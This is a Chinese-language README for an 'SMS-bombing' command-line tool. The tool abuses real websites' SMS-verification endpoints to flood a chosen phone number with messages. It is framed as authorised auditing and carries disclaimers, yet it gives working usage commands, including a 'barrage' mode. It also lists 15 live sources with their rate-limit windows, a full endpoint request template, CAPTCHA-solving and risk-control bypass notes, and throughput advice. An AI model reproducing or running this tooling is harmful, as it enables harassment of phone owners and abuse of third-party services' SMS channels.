# SMS-Bombing · 短信通道实收审计

> **本项目是一个个人学习 / 安全研究项目，不是产品，不提供任何可用性与合规性保证。**
> 仅用于在**已获得明确授权**的前提下，评估自有或受托系统的短信通道健壮性与风控有效性。
> 严禁用于对任何未经授权的号码、站点或人进行骚扰。使用者须自行承担全部法律责任。

这个项目研究的不是“怎么发”，而是**“发出去的这个接口，到底有没有真发”**。

摸过 1400+ 条所谓“短信轰炸接口”，结论反直觉：**九成接口返回“发送成功”，短信一条都不会到。**

| 统计项 | 数量 |
|---|---|
| 摸过的接口 | 1404 |
| 零成本判活后还活着的 | 76（5%） |
| 用真号实测“返回成功”的 | 31 |
| 拿“到达时刻”对账后确认真下发的 | 8 |
| 对非法号也回成功的空壳 | 12（已全部剔除，不入库） |
| **仓库实际收录** | **15** |

仓库只保留**能产生真实结果的源**：8 条现在仍能到达 + 7 条曾经到达但当前受限。
空壳源（返回成功、零到达）已从 `data/sources.json` 删除，一条不留。

---

## 三条铁律

1. **“发送成功”不等于下发。** 池化源里大量返回成功却零到达，同一套建站模板甚至返回
   `{"message":"发送失败，请检查短信配置是否正确"}` —— 通道根本没配。
2. **“风控拦截”不等于没发。** 猫眼返回 `101190 user_login_yoda_verify`，页面提示要验证，短信照到。
3. **唯一可信判据是时间戳对账**：`logs/send_log.jsonl` 的调用时刻 × 短信到达时刻（±90s）。
   次要证据是**同号二次请求是否被频控拦住** —— 空壳接口永远不会频控，“被拦住”反而是它在真发的证明。

---

## 安装

```bash
pip install .                 # 核心只用标准库，零依赖
pip install ".[captcha]"      # 过码（豆瓣/沪江/很火）：ddddocr + Pillow
pip install ".[browser]"      # 浏览器兜底：websocket-client
```

---

## 用法

### 1. 列表

```bash
python -m smsbomb list        # 15 条源 + 带宽 + 窗口 + 实收状态
python -m smsbomb list --json
```

### 2. 零成本探活（打非法号，不产生任何短信）

```bash
python -m smsbomb probe --workers 12
```

| 返回 | 含义 |
|---|---|
| `手机格式有误 / 号码不正确` | **参数名写对、通道活着**，可以打真号 |
| `手机号码不能为空` | **参数名写错了**，换字段名 |
| `发送成功`（对 `12345` 也成功） | **空壳**，直接丢 |

这一条能省掉 90% 的无谓请求，也解释了为什么很多“可用接口清单”是废的：
它们只验证了“HTTP 200 + 成功文案”。

### 3. 单源 / 多源

```bash
python -m smsbomb send douban 13800000000
python -m smsbomb send muchong 13800000000 --dry-run   # 只渲染请求，不发
python -m smsbomb burst 13800000000 --rounds 3 --gap 3 --keys douban,hujiang,henhuo
```

### 4. 双策略编排

规则：**无频控源高频连打；有频控源最多 2 枪，撞限立刻封源。**

```bash
python -m smsbomb barrage 13800000000 --minutes 10 --unlimited-gap 3
python -m smsbomb barrage 13800000000 --only-unlimited
```

- `UNLIMITED`：按 `--unlimited-gap` 秒连打，撞总量配额自动封闭
- `LIMITED`：两次之间等 `window` 秒，最多 `cap` 次；命中任何频控词立即 `CLOSED`
- 全部封闭后提前退出，不空转

### 5. 实收对账（唯一能定真伪的步骤）

```bash
# logs/receipts.txt 一行一条：「时间 签名」
# 12:55 好未来
# 12:26 9377游戏
python -m smsbomb ledger join 13800000000 --file logs/receipts.txt --apply
python -m smsbomb ledger stats 13800000000
```

输出每源「到达 / 发送」命中率，命中率 0 的自动标 `HOLLOW` 并写回 `data/reality.json`。

### 6. 浏览器兜底（实验性）

```bash
# 先以 --remote-debugging-port=9222 启动 Chrome
python -m smsbomb browser 13800000000 gaotu --port 9222
```

---

## 15 条源的实测状态

### 当前仍能到达（8 条，全部限频）

| 源 | 签名 | 窗口 | 通道 | 说明 |
|---|---|---|---|---|
| 豆瓣 | 豆瓣网 | 180s | 纯 HTTP | 6 位字符码，参数名必须 `captcha_id` + `captcha_solution` |
| 沪江系 | 沪江 | 60s | 纯 HTTP | `api_v2` 取码带 token，提交必须 `imgcode`+`token`；三站共享窗口 |
| 很火 App | 速通互联/北京速通/北京云渚 | 120s | 纯 HTTP | 验证码按**号码绑定**，取图必须带 phone |
| 阿卡索 B2B | 阿卡索 | 60s | 纯 HTTP | `B2B_SendSmsCode` 独立通道，与 C 端不同频控域 |
| 聚合数据 | 天聚地合(苏州) | 180s | 浏览器 | 注册页点发送 |
| 高途 | 高途 | 300s | 浏览器 | 腾讯 TCaptcha |
| 猫眼电影 | 猫眼电影 | 300s | 浏览器 | 返回 `101190` yoda 风控但短信真发 |
| 微盟 | 微盟 | 300s | 浏览器 | 腾讯 TCaptcha 点选前置 |

### 曾经到达、当前受限（7 条）

| 源 | 曾实收 | 状态 | 窗口 | 受限原因 |
|---|---|---|---|---|
| 小木虫 | 23 | QUOTA_OUT | 无冷却 | 总量配额打满：`code:98 短信发送数量超限制` |
| 9377 游戏 | 8 | DEAD_QUOTA | 60s | 配额耗尽，`ret:-2 发送失败` |
| 网易企业邮 | 1 | RATE_HARD | 180s | 本号被锁，`403 输入过于频繁` |
| 网易云游戏 | 1 | RATE_HARD | 300s | 易盾标记 `1125 need_yidun_validate` |
| 巨人网络 | 1 | RATE_IP | 120s | IP 级频繁；参数名是 `phone` 不是 `mobile` |
| 劳动保障新闻网 | 0 | BLOCKED_CAPTCHA | 60s | 图形码前置，未打通 |
| 画啦啦 | 0 | FIRST_FREE | 120s | 首条免码，第 2 条起 `4011` 要图形码 |

> 前 5 条属于**消耗型**（配额/号/IP），换号或换 IP 可能恢复；后 2 条属于**结构型**（图形码前置），
> 不解决验证码永远不会成功。

---

## 数据模型

源全部由 `data/sources.json` 描述，**加源不用改代码**：

```json
{
  "key": "muchong",
  "name": "小木虫",
  "method": "POST",
  "url": "https://muchong.com/bbs/api.php?ac=sendsms&type=login&in_xmc=1&rd={rand}",
  "headers": {"Referer": "https://muchong.com/bbs/"},
  "payload": "tel={phone}&rcode=0&tel_num=1&smssubmit=1",
  "ok_words": ["短信发送成功"],
  "handler": null,
  "bandwidth": "UNLIMITED",
  "window": 0,
  "cap": 23,
  "status": "QUOTA_OUT",
  "sig": "好未来",
  "note": "无同号冷却，11 连发全中；总量配额约 23 条/时段"
}
```

| 字段 | 说明 |
|---|---|
| `key` / `name` | 命令行引用名 / 展示名 |
| `method` / `url` / `headers` / `payload` | 请求模板，`payload` 可为 query 串、JSON 或 `{k:v}` |
| `ok_words` | 成功文案，命中即判 SENT |
| `handler` | 需过码 / 二次提交时指向 `smsbomb/plugins.py` 里的实现 |
| `bandwidth` | `UNLIMITED` / `LIMITED` / `LOCKED` / `BROWSER_ONLY` |
| `window` / `cap` | 同号冷却秒数 / 单窗口最多打几次 |
| `status` | `REAL` / `QUOTA_OUT` / `RATE_HARD` / `RATE_IP` / `DEAD_QUOTA` / `BLOCKED_CAPTCHA` / `FIRST_FREE` / `UNTESTED` |
| `sig` | 实收确认的短信签名，归属用 |
| `note` | 复现要点 |

占位符：`{phone}` `{cc}`（`+86-xxx`）`{intl}`（`86xxx`）`{rand}` `{ts}` `{uuid}`。

`data/reality.json` 是实收对账的覆盖层：`{key: {sig, status, received, note}}`，
`ledger join --apply` 只写这里，不动 `sources.json`。

---

## 目录

```
smsbomb/
  net.py        统一 HTTP（强制直连，绕 fake-ip）
  judge.py      响应形态判定（频控 > 过码 > 强失败 > 成功）
  captcha.py    ddddocr 封装 + 算式求解（÷ × 放大 3 倍）
  sources.py    源装载 + 占位符渲染
  engine.py     唯一发送出口 + 全量落账
  plugins.py    过码/二次提交类源
  probe.py      非法号零成本探活
  barrage.py    双策略状态机
  ledger.py     实收对账（真伪的唯一判据）
  browser.py    浏览器兜底（实验性，CDP）
  cli.py        命令行入口
data/
  sources.json  15 条源（唯一事实来源）
  reality.json  实收状态覆盖层
```

---

## 已知边界

打不通的不是“接口死了”，而是前置条件：

| 前置 | 站点示例 | 需要 |
|---|---|---|
| 腾讯 TCaptcha 点选 | 草料、ProcessOn、微盟 | 打码平台 / 轨迹模型 |
| 阿里 FEC `wsw-yzw` | 迪卡侬 | 真实页面执行 JS |
| 美团 yoda | 猫眼 | `h5_fingerprint`（H5guard.js 现算） |
| 极验滑块 | 4399、B 站 | 轨迹 / 打码 |
| 网易易盾 | 网易云游戏 | 设备指纹 |
| RSA / sign | 58、转转、画啦啦第 2 条 | 逆向签名 |

真正的瓶颈不是源数量，而是**单源同号频控 + 号码疲劳**：8 条可打源全是“每窗口 2 枪”，
冷号稳态约 10 条/分钟，要压到 5s 以内需要 12+ 个独立频控域或号码池。

---

## 免责声明

1. **本项目仅用于学习与研究**：作者编写它的目的，是理解短信通道的判活方式、频控形态、
   验证码前置与“响应文案不可信”这一工程现象，并沉淀一套可复现的审计方法。它不是工具产品，
   不面向任何实际业务场景。
2. **仅限授权环境**：如需在真实系统上验证，必须取得系统所有者或运营方的**书面授权**，
   并在其指定的测试号码、测试时段内进行。未经授权对任何号码或站点发起请求，可能违反
   《中华人民共和国网络安全法》《个人信息保护法》《反电信网络诈骗法》及运营商规则。
3. **禁止用于骚扰**：任何以骚扰、报复、勒索、营销轰炸为目的的使用，均违背本项目初衷，
   作者明确反对并谴责此类行为。
4. **数据与代码现状**：仓库内不含任何真实手机号，所有示例号码均为占位符（`13800000000`
   等）；源清单是历史实测记录，多数已失效，**不保证可用**。
5. **责任承担**：使用者应自行评估行为的合法性与后果。因使用、修改或分发本项目产生的
   任何直接或间接损失、法律责任，均由使用者自行承担，作者不承担任何责任。
6. **许可**：MIT。在遵守上述声明的前提下可自由使用、修改、分发。
